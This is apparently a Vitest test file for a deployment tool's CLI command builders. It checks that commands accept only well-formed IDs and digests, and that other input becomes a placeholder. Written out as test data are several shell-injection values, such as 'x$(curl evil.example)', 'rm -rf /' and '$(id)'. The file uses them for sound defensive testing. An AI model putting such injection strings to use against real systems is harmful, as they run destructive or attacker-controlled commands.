import { describe, expect, it } from "vitest";
import { APP_ID, ENV_ID, OP_ID, ORG_ID, PLAN_ID, PROJECT_ID, operation, secretRef } from "../../test/fixtures";
import {
  appChangeCommand,
  approvalCli,
  backupCli,
  bindBody,
  cli,
  domainCli,
  envCreateBody,
  heldCommands,
  isUuid,
  notificationCli,
  projectCreateBody,
  restoreCli,
  revokeBody,
  rotateBody,
  routeScope,
  secretCli,
  securityCli,
  serverAddBody,
  setBody,
  specApplyBody,
  testBody,
} from "./cli";

describe("first administrator guide", () => {
  it("keeps registration, verification and token replacement separate", () => {
    expect(cli.setupStatus()).toBe("sudo /usr/local/bin/codename setup --status -o json");
    expect(cli.setupBegin()).toBe("sudo /usr/local/bin/codename setup --account owner");
    expect(cli.setupResume()).toBe("sudo /usr/local/bin/codename setup --resume");
    expect(cli.setupRenew()).toContain('codename-server init --resume --installation "$installation_id"');
    expect(cli.setupRenew()).toContain("--setup-token-file /etc/codename/setup-token");
  });
});

const SCOPE = { org: ORG_ID, project: PROJECT_ID, environment: ENV_ID };
const FLAGS = `--org ${ORG_ID} --project ${PROJECT_ID} --environment ${ENV_ID}`;

describe("cli commands", () => {
  it("pins previews to a single app generation and placement", () => {
    const suffix = `--base-generation 7 --dry-run ${FLAGS}`;
    const make = (change: Parameters<typeof appChangeCommand>[3]) => appChangeCommand(SCOPE, APP_ID, 7, change);
    const digest = `sha256:${"a".repeat(64)}`;
    const commit = "b".repeat(40);
    const placement = "00000000-0000-4000-8000-000000000031";
    const revision = "00000000-0000-4000-8000-000000000032";
    expect(make({ kind: "image", digest })).toBe(`codename app deploy ${APP_ID} --digest ${digest} ${suffix}`);
    expect(make({ kind: "git", commit })).toBe(`codename app deploy ${APP_ID} --source-sha ${commit} ${suffix}`);
    expect(make({ kind: "revision", revision })).toBe(`codename app deploy ${APP_ID} --revision-id ${revision} ${suffix}`);
    expect(make({ kind: "scale", placement, replicas: "100" })).toBe(
      `codename app scale ${APP_ID} --placement-id ${placement} --replicas 100 ${suffix}`,
    );
    expect(make({ kind: "stop", placement })).toBe(
      `codename app scale ${APP_ID} --placement-id ${placement} --replicas 0 ${suffix}`,
    );
    expect(make({ kind: "restart", placement })).toBe(`codename app restart ${APP_ID} --placement-id ${placement} ${suffix}`);
    expect(make({ kind: "rollback", placement, revision })).toBe(
      `codename release rollback ${APP_ID} --placement-id ${placement} --revision-id ${revision} ${suffix}`,
    );
  });

  it("omits incomplete or malformed commands", () => {
    const make = (change: Parameters<typeof appChangeCommand>[3]) => appChangeCommand(SCOPE, APP_ID, 7, change);
    const change = { kind: "restart", placement: APP_ID } as const;
    expect(appChangeCommand({ org: ORG_ID }, APP_ID, 7, change)).toBeUndefined();
    expect(appChangeCommand(SCOPE, APP_ID, 0, change)).toBeUndefined();
    expect(appChangeCommand(SCOPE, APP_ID, 2 ** 54, change)).toBeUndefined();
    expect(appChangeCommand(SCOPE, "x;echo", 7, change)).toBeUndefined();
    for (const replicas of ["", "0", "01", "1.0", "1e1", "101", "1|cat"]) {
      expect(make({ kind: "scale", placement: APP_ID, replicas })).toBeUndefined();
    }
    expect(make({ kind: "restart", placement: APP_ID + "; echo" })).toBeUndefined();
    expect(make({ kind: "stop", placement: "--all" })).toBeUndefined();
    expect(make({ kind: "rollback", placement: APP_ID, revision: "" })).toBeUndefined();
    expect(make({ kind: "image", digest: `sha256:${"0".repeat(64)}` })).toBeUndefined();
    expect(make({ kind: "git", commit: "main" })).toBeUndefined();
    expect(make({ kind: "revision", revision: "--all" })).toBeUndefined();
  });
  it("builds the plan-apply commands with the scope and a JSON body from stdin", () => {
    expect(cli.appDeploy(APP_ID, SCOPE)).toBe(`codename app deploy ${APP_ID} --dry-run --from-stdin ${FLAGS} < deploy.json`);
    expect(cli.releaseRollback(APP_ID, SCOPE, { placement: PLAN_ID, revision: OP_ID })).toBe(
      `codename release rollback ${APP_ID} --placement-id ${PLAN_ID} --revision-id ${OP_ID} --dry-run ${FLAGS}`,
    );
    expect(cli.specApply(SCOPE)).toBe(`codename spec apply --dry-run --from-stdin ${FLAGS} < spec-plan.json`);
    expect(cli.envCreate({ org: ORG_ID, project: PROJECT_ID })).toBe(
      `codename env create --dry-run --from-stdin --org ${ORG_ID} --project ${PROJECT_ID} < env.json`,
    );
    expect(cli.serverAdd({ org: ORG_ID })).toBe(`codename server add --dry-run --from-stdin --org ${ORG_ID} < server.json`);
    expect(routeScope({ org: ORG_ID, project: PROJECT_ID, env: ENV_ID })).toEqual(SCOPE);
  });

  it("puts the plan digest in --plan-digest", () => {
    const digest = `sha256:${"0f".repeat(32)}`;
    expect(cli.planApply(PLAN_ID, digest)).toBe(`codename plan apply ${PLAN_ID} --plan-digest ${digest}`);
    expect(cli.planApply()).toBe(`codename plan apply <plan-id> --plan-digest <digest>`);
  });

  it("follows logs, with the service only when it is a plain name", () => {
    expect(cli.appLogs(APP_ID, SCOPE)).toBe(`codename app logs ${APP_ID} --follow ${FLAGS}`);
    expect(cli.appLogs(APP_ID, SCOPE, "api")).toBe(`codename app logs ${APP_ID} --follow --service api ${FLAGS}`);
    expect(cli.appLogs(APP_ID, SCOPE, "api; rm -rf ~")).toBe(`codename app logs ${APP_ID} --follow ${FLAGS}`);
  });

  it("never lets text from the URL or the API into a command", () => {
    const hostile = "x$(curl evil.example)";
    expect(isUuid(hostile)).toBe(false);
    expect(cli.appDeploy(hostile, { org: hostile })).toBe(
      "codename app deploy <app-id> --dry-run --from-stdin --org <org-id> --project <project-id> --environment <environment-id> < deploy.json",
    );
    expect(cli.operationWait(hostile)).toBe("codename operation wait <operation-id>");
    expect(cli.planApply(PLAN_ID, `sha256:x' ; rm -rf ~ '`)).toBe(`codename plan apply ${PLAN_ID} --plan-digest <digest>`);
    expect(cli.releaseRollback(APP_ID, SCOPE, { placement: hostile, revision: hostile })).toContain("--placement-id <placement-id> --revision-id <revision-id>");
  });
});

describe("review commands for holds", () => {
  const held = operation({ type: "planAppDeploy", phase: "Held", status: { reason: "result-unknown", releaseRef: PLAN_ID } });
  const decisions = (op: typeof held) => heldCommands(op).map((c) => c.resolution);

  it("offers only applicable previews and pins the reviewed generation", () => {
    const op = { ...held, metadata: { ...held.metadata, generation: 7 } };
    expect(decisions(op)).toEqual(["retry", "skip", "rollback"]);
    expect(heldCommands(op)[0]?.command).toBe(
      `codename operation resolve-held ${OP_ID} --org ${ORG_ID} --base-generation 7 --resolution retry --reason "$REASON" --dry-run`,
    );
    expect(decisions({ ...op, status: { ...op.status, reason: "policy-changed" } })).toEqual(["skip", "rollback"]);
    expect(decisions({ ...op, status: { ...op.status, releaseRef: "" } })).toEqual(["retry", "skip"]);
    expect(decisions(operation({ type: "planResolveHeldOperation", phase: "Held", subject: { kind: "Operation", uid: OP_ID },
      status: { reason: "policy-changed" } }))).toEqual(["skip"]);
    for (const reason of ["risk-escalated", "ai-disabled", "principal-revoked"] as const) {
      expect(decisions({ ...op, status: { ...op.status, reason } })).toContain("retry");
    }
  });

  it("omits remote actions for host recovery, unrelated work and malformed identities", () => {
    expect(decisions({ ...held, status: { ...held.status, reason: "cp-history-regressed" } })).toEqual([]);
    expect(decisions({ ...held, status: { ...held.status, phase: "Succeeded" } })).toEqual([]);
    expect(decisions({ ...held, spec: { ...held.spec, type: "planBackup" } })).toEqual([]);
    expect(decisions(operation({ type: "planAppDeploy", phase: "Held" }))).toEqual([]);
    for (const patch of [{ uid: "bad-id" }, { org: "bad-id" }, { generation: 0 }, { generation: 1.2 }, { generation: 2 ** 54 }]) {
      expect(decisions({ ...held, metadata: { ...held.metadata, ...patch } })).toEqual([]);
    }
  });

  it("makes a secret recovery preview only for a live reference under review in this org", () => {
    const secret = secretRef(PLAN_ID, "untrusted label", "DATABASE_URL", { needsReview: true }, { generation: 5 });
    expect(secretCli.reviewRevoke(secret, ORG_ID)).toBe(
      `codename secret revoke ${PLAN_ID} --org ${ORG_ID} --base-generation 5 --dry-run`,
    );
    expect(secretCli.reviewRevoke(secret, PROJECT_ID)).toBeUndefined();
    expect(secretCli.reviewRevoke(secretRef(PLAN_ID, "normal"), ORG_ID)).toBeUndefined();
    expect(secretCli.reviewRevoke({ ...secret, status: { ...secret.status, phase: "Decommissioned" } }, ORG_ID)).toBeUndefined();
    expect(secretCli.reviewRevoke({ ...secret, metadata: { ...secret.metadata, generation: -2 } }, ORG_ID)).toBeUndefined();
    expect(secretCli.reviewRevoke({ ...secret, metadata: { ...secret.metadata, uid: "x;bad" } }, ORG_ID)).toBeUndefined();
  });
});

describe("SC-07 security", () => {
  const ORG = "00000000-0000-4000-8000-0000000000a1";
  const TOKEN = "00000000-0000-4000-8000-00000000a001";

  describe("SC-07 CLI commands", () => {
    it("builds the token commands the CLI has", () => {
      expect(securityCli.status()).toBe("codename status");
      expect(securityCli.tokenList(ORG)).toBe(`codename token list --org-id ${ORG}`);
      expect(securityCli.tokenList(ORG, "ai")).toBe(`codename token list --org-id ${ORG} --kind ai`);
      expect(securityCli.tokenCreate(ORG, "ai")).toBe(
        `codename token create --kind ai --org-id ${ORG} --credential-file token.txt --from-stdin < request.json`,
      );
      expect(securityCli.tokenRevoke(TOKEN, ORG)).toBe(`codename token revoke ${TOKEN} --org-id ${ORG}`);
      expect(securityCli.aiDisable(ORG)).toBe(`codename ai disable --org-id ${ORG} --from-stdin < request.json`);
    });

    it("never lets a token value or a created secret into a command", () => {
      expect(securityCli.tokenCreate(ORG, "pat")).toContain("--credential-file");
      expect(securityCli.tokenCreate(ORG, "pat")).not.toMatch(/cdn_/);
    });

    it("turns values with the wrong shape into placeholders", () => {
      expect(securityCli.tokenRevoke("x; rm -rf /", "$(id)")).toBe("codename token revoke <token-id> --org-id <org-id>");
      expect(securityCli.tokenList("nope", "a b")).toBe("codename token list --org-id <org-id>");
      expect(securityCli.aiDisable(undefined)).toContain("--org-id <org-id>");
    });

    it("carries only safe audit filters", () => {
      expect(securityCli.auditList(ORG)).toBe(`codename audit list --org-id ${ORG}`);
      expect(securityCli.auditList(ORG, { action: "createToken", from: "2026-12-01T00:00:00Z", until: "2026-12-02T00:00:00Z" })).toBe(
        `codename audit list --org-id ${ORG} --action createToken --from 2026-12-01T00:00:00Z --until 2026-12-02T00:00:00Z`,
      );
      expect(securityCli.auditList(ORG, { action: "a;b", from: "2026-12-01", until: "$(id)" })).toBe(
        `codename audit list --org-id ${ORG} --action <action> --from <from> --until <until>`,
      );
    });
  });
});

describe("SC-12 domains and tunnels", () => {
  const U = "00000000-0000-4000-8000-000000000001";
  const scope = { org: U, project: U, environment: U };

  describe("SC-12 CLI commands", () => {
    it("builds the plan and read commands from validated IDs", () => {
      expect(domainCli.routeSet(scope)).toBe(
        `codename route set --dry-run --from-stdin --org ${U} --project ${U} --environment ${U} < route.json`,
      );
      expect(domainCli.routeVerify(U, scope)).toBe(
        `echo '{}' | codename route verify ${U} --org-id ${U} --project-id ${U} --environment-id ${U} --from-stdin`,
      );
      expect(domainCli.routeShow(U, scope)).toBe(
        `codename route show ${U} --org-id ${U} --project-id ${U} --environment-id ${U} -o json`,
      );
      expect(domainCli.tunnelConnect(U)).toBe(`codename tunnel connect --dry-run --from-stdin --org ${U} < tunnel.json`);
      expect(domainCli.tunnelShow(U, U)).toBe(`codename tunnel show ${U} --org-id ${U} -o json`);
      expect(domainCli.tunnelRotate(U, U, 3)).toBe(
        `echo '{"baseGeneration":3,"compromised":false}' | codename tunnel rotate ${U} --org ${U} --dry-run --from-stdin`,
      );
      expect(domainCli.tunnelRotate(U, U, 3, true)).toContain('"compromised":true');
    });

    it("replaces anything that is not a UUID with its placeholder", () => {
      const evil = "x'; rm -rf / #";
      expect(domainCli.routeVerify(evil, { org: evil, project: undefined, environment: "nope" })).toBe(
        "echo '{}' | codename route verify <route-id> --org-id <org-id> --project-id <project-id> --environment-id <environment-id> --from-stdin",
      );
      expect(domainCli.tunnelRotate(evil, evil, -1)).toBe(
        `echo '{"baseGeneration":<n>,"compromised":false}' | codename tunnel rotate <tunnel-id> --org <org-id> --dry-run --from-stdin`,
      );
      expect(rotateBody(1.5, false)).toContain("<n>");
    });
  });
});

describe("SC-13 backups", () => {
  const U = (n: number) => `00000000-0000-4000-8000-0000000000${n.toString(16).padStart(2, "0")}`;

  describe("SC-13 commands", () => {
    it("builds client commands with placeholders for malformed IDs", () => {
      expect(backupCli.show(U(5))).toBe(`codename backup show ${U(5)}`);
      expect(backupCli.show("x; rm -rf /")).toBe("codename backup show <backup-id>");
      expect(backupCli.verify(U(5))).toBe(`codename backup verify ${U(5)} --dry-run --from-stdin < verify.json`);
      expect(backupCli.destinationVerify(U(6))).toBe(`echo '{}' | codename backup-destination verify ${U(6)} --from-stdin`);
    });

    it("builds the host restore commands and fills only a well-formed digest", () => {
      const digest = `sha256:${"ab".repeat(32)}`;
      expect(restoreCli.restore(digest, false)).toContain(`--from ${digest} `);
      expect(restoreCli.restore(digest, true)).toMatch(/ --drill$/);
      expect(restoreCli.restore("sha256:zz; id", false)).toContain("--from <archive-digest> ");
      expect(restoreCli.trust()).toContain("--previous-cp-stopped");
      expect(restoreCli.unlock()).toBe("codename-server restore unlock --recovery-key <file>");
    });
  });
});

describe("SC-14 approvals", () => {
  const APPROVAL_ID = "00000000-0000-4000-8000-0000000000f1";
  const DIGEST = `sha256:${"ab".repeat(32)}`;

  describe("approval CLI commands", () => {
    it("uses the same unquoted reviewed digest for both decisions and the approved apply", () => {
      expect(approvalCli.approve(APPROVAL_ID, ORG_ID, DIGEST)).toBe(
        `codename approval approve ${APPROVAL_ID} --org-id ${ORG_ID} --plan-digest ${DIGEST}`,
      );
      expect(approvalCli.deny(APPROVAL_ID, ORG_ID, DIGEST)).toBe(
        `codename approval deny ${APPROVAL_ID} --org-id ${ORG_ID} --plan-digest ${DIGEST}`,
      );
      expect(approvalCli.show(APPROVAL_ID, ORG_ID)).toBe(`codename approval show ${APPROVAL_ID} --org-id ${ORG_ID} -o json`);
      expect(approvalCli.applyWithApproval("00000000-0000-4000-8000-000000000902", APPROVAL_ID, DIGEST)).toBe(
        `codename plan apply 00000000-0000-4000-8000-000000000902 --plan-digest ${DIGEST} --approval-ref ${APPROVAL_ID}`,
      );
      expect(approvalCli.list(ORG_ID)).toBe(`codename approval list --org-id ${ORG_ID}`);
    });

    it("replaces anything that is not a UUID or digest with a placeholder", () => {
      const hostile = "x'; rm -rf / #";
      const command = approvalCli.approve(hostile, hostile, hostile);
      expect(command).toBe("codename approval approve <approval-id> --org-id <org-id> --plan-digest <digest>");
      expect(approvalCli.deny(hostile, hostile, `"${DIGEST}"`)).toBe("codename approval deny <approval-id> --org-id <org-id> --plan-digest <digest>");
      expect(approvalCli.approve(APPROVAL_ID, ORG_ID, `sha256:${"0".repeat(64)}`)).toContain("--plan-digest <digest>");
      expect(approvalCli.applyWithApproval(hostile, hostile, "sha256:short")).toBe(
        "codename plan apply <plan-id> --plan-digest <digest> --approval-ref <approval-id>",
      );
      expect(cli.planShow(hostile)).toBe("codename plan show <plan-id> -o json");
    });
  });
});

describe("settings: secrets", () => {
  const ORG = "00000000-0000-4000-8000-0000000000a1";
  const PROJECT = "00000000-0000-4000-8000-000000000301";
  const ENV = "00000000-0000-4000-8000-000000000401";
  const SECRET = "00000000-0000-4000-8000-000000000f40";

  describe("secret CLI commands", () => {
    it("never puts a value on the command line: set reads stdin", () => {
      expect(secretCli.set({ org: ORG })).toBe(
        `codename secret set <KEY> --org ${ORG} --purpose runtime --base-generation 0 --from-stdin --dry-run < secret.txt`,
      );
      expect(secretCli.set({ org: ORG, project: PROJECT, environment: ENV }, "DATABASE_URL", 3)).toBe(
        `codename secret set DATABASE_URL --org ${ORG} --project ${PROJECT} --environment ${ENV} --purpose runtime --base-generation 3 --from-stdin --dry-run < secret.txt`,
      );
    });

    it("turns anything that is not an ID or a key into a placeholder", () => {
      expect(secretCli.set({ org: "x; rm -rf /" }, "db url; ls", -1)).toBe(
        "codename secret set <KEY> --org <org-id> --purpose runtime --base-generation 0 --from-stdin --dry-run < secret.txt",
      );
      expect(secretCli.bind("$(evil)", { org: ORG })).toBe(
        `codename secret bind <secret-ref-id> --dry-run --from-stdin --org ${ORG} < bind.json`,
      );
      expect(secretCli.revoke(SECRET, { org: undefined })).toBe(
        `codename secret revoke ${SECRET} --dry-run --from-stdin --org <org-id> < revoke.json`,
      );
      expect(secretCli.list(ORG)).toBe(`codename secret list --org ${ORG}`);
      expect(secretCli.show(SECRET, ORG)).toBe(`codename secret show ${SECRET} --org-id ${ORG} -o json`);
    });

    it("shows the plan bodies the API expects", () => {
      expect(bindBody()).toContain('"applicationRef"');
      expect(bindBody()).toContain('"delivery":"file"');
      expect(revokeBody()).toBe('{"baseGeneration":<n>}');
    });
  });
});

describe("settings: notifications", () => {
  const ORG = "00000000-0000-4000-8000-0000000000a1";
  const ID = "00000000-0000-4000-8000-0000000a1e01";

  describe("notification CLI commands", () => {
    it("builds set and test as plan-apply commands", () => {
      expect(notificationCli.set(ORG)).toBe(`codename notification set --dry-run --from-stdin --org ${ORG} < notification.json`);
      expect(notificationCli.test(ID, ORG)).toBe(`codename notification test ${ID} --dry-run --from-stdin --org ${ORG} < test.json`);
      expect(notificationCli.test(ID, ORG, 5)).toBe(`codename notification test ${ID} --base-generation 5 --dry-run --org ${ORG}`);
      expect(notificationCli.test(ID, ORG, -1)).not.toContain("--base-generation");
      expect(notificationCli.list(ORG)).toBe(`codename notification list --org ${ORG}`);
      expect(notificationCli.show(ID, ORG)).toBe(`codename notification show ${ID} --org-id ${ORG} -o json`);
    });

    it("turns anything that is not an ID into a placeholder", () => {
      expect(notificationCli.test("ops; rm -rf /", "$(x)")).toBe(
        "codename notification test <notification-id> --dry-run --from-stdin --org <org-id> < test.json",
      );
    });

    it("shows the plan bodies the API expects", () => {
      expect(setBody()).toContain('"eventTypes"');
      expect(setBody()).toContain('"baseGeneration"');
      expect(testBody()).toBe('{"baseGeneration":<n>}');
    });
  });
});

describe("empty-state request bodies", () => {
  /** A placeholder becomes a value that satisfies the schema (a name, an IP, a UUID, an image). */
  function parse(body: string): Record<string, unknown> {
    const filled = body
      .replace("<placement-group-id>", "00000000-0000-4000-8000-000000000001")
      .replace("<registry-host>/<repository>:<tag>", "registry.example.test/team/hello:workload")
      .replace("<private-ip>", "100.64.0.12")
      .replace("<name>", "node-1");
    expect(filled).not.toMatch(/[<>]/);
    return JSON.parse(filled) as Record<string, unknown>;
  }

  const keys = (value: unknown) => Object.keys(value as object).sort();

  it("server.json has the required properties of ServerPlan and ServerSpec", () => {
    // ServerPlan required: name, spec, baseGeneration. ServerSpec required: roles, network. PrivateNetwork required: provider (byo also takes privateAddress).
    const body = parse(serverAddBody());
    expect(keys(body)).toEqual(["baseGeneration", "name", "spec"]);
    expect(keys(body.spec)).toEqual(["network", "roles"]);
    expect(keys((body.spec as { network: unknown }).network)).toEqual(["privateAddress", "provider"]);
    expect(serverAddBody()).toContain('"provider": "byo"');
  });

  it("project.json and env.json have the required properties of NamedPlan and EnvironmentPlan", () => {
    // NamedPlan required: name, baseGeneration. EnvironmentPlan required: name, baseGeneration (protected is optional).
    expect(keys(parse(projectCreateBody()))).toEqual(["baseGeneration", "name"]);
    expect(keys(parse(envCreateBody()))).toEqual(["baseGeneration", "name"]);
    expect(parse(projectCreateBody()).baseGeneration).toBe(0);
  });

  it("spec-plan.json has the required properties of SpecPlan and the one-service app of the first-deployment guide", () => {
    // SpecPlan required: documents, baseGenerations. ApplicationDeclaration required: apiVersion, kind, metadata, spec. ApplicationSpec required: services, placements.
    const body = parse(specApplyBody());
    expect(keys(body)).toEqual(["baseGenerations", "documents"]);
    expect(body.baseGenerations).toEqual({ "Application/hello": 0 });
    const doc = (body.documents as Array<{ spec: { services: Record<string, unknown>; placements: unknown[] } }>)[0]!;
    expect(keys(doc)).toEqual(["apiVersion", "kind", "metadata", "spec"]);
    expect(keys(doc.spec)).toEqual(["placements", "services", "source"]);
    expect(Object.keys(doc.spec.services)).toEqual(["web"]);
    expect(keys(doc.spec.placements[0])).toEqual(["groupRef", "name", "replicas", "service"]);
    expect(specApplyBody()).toContain('"port": 8080');
  });

  it("is pretty-printed with two spaces", () => {
    expect(projectCreateBody()).toBe('{\n  "name": "<name>",\n  "baseGeneration": 0\n}');
  });
});
